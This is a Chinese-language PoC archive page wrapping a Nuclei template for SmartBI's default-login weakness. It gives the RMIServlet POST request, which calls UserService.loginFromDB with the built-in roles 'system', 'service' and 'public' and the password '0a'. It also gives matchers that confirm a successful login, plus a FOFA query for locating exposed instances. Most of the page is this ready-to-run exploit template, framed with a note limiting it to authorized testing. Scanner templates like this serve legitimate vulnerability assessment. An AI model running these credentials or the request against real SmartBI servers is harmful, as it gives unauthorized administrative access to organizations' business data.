---
title: 'smartbi-default-login: SmartBI - Default Login'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: SmartBI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/smartbi/smartbi-default-login.yaml
biupoc_url: https://poc.biu.life/ti/mYANkMX2ncD1uCWJ5OzWTQLsy9brv_uKdpGHDoZ8y4jwPF0uwNoM7WrIQWH1zbZReMYC6C2TydVZdl7Pmw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/smartbi/smartbi-default-login.yaml
- https://s4e.io/tools/smartbi-default-login-scanner
- https://www.smartbi.info/
- https://demo.smartbi.com.cn/
- https://www.o2oa.net/cms/appmarket/383.html
- https://www.smartbi.ca/en/login/
---

# smartbi-default-login: SmartBI - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mYANkMX2ncD1uCWJ5OzWTQLsy9brv_uKdpGHDoZ8y4jwPF0uwNoM7WrIQWH1zbZReMYC6C2TydVZdl7Pmw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SmartBI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Smartbi Default User Weak Password were discovered.

## PoC

```yaml
id: smartbi-default-login

info:
  name: SmartBI - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Smartbi Default User Weak Password were discovered.
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzIwMDk1MjMyMg==&mid=2247491565&idx=1&sn=eb2af62a72167c6f82ae8ec3db878511
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/smartbi-default-user-weakpass.yaml
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Smartbi%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="SMARTBI"
  tags: smartbi,default-login,vuln

http:
  - raw:
      - |
        POST {{path}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        className=UserService&methodName=loginFromDB&params=["{{role}}","0a"]

    payloads:
      path:
        - /smartbi/vision/RMIServlet
        - /vision/RMIServlet

      role:
        - system
        - service
        - public
    attack: pitchfork
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"result":true'
          - '"retCode":0'
        condition: and

      - type: word
        part: header
        words:
          - 'text/plain'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bee034602d7650406a9299155282f51ab9f70ee9ce5d173bd5bc69fca1214ad9022010c66e9485432d52a8b47cf25e125b44d24dc215b413ecad5971059459a17e09:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_smartbi-default-login-smartbi-default-login.yaml`](../../pocs/2025/2025_smartbi-default-login-smartbi-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/smartbi/smartbi-default-login.yaml
- https://s4e.io/tools/smartbi-default-login-scanner
- https://www.smartbi.info/
- https://demo.smartbi.com.cn/
- https://www.o2oa.net/cms/appmarket/383.html
- https://www.smartbi.ca/en/login/
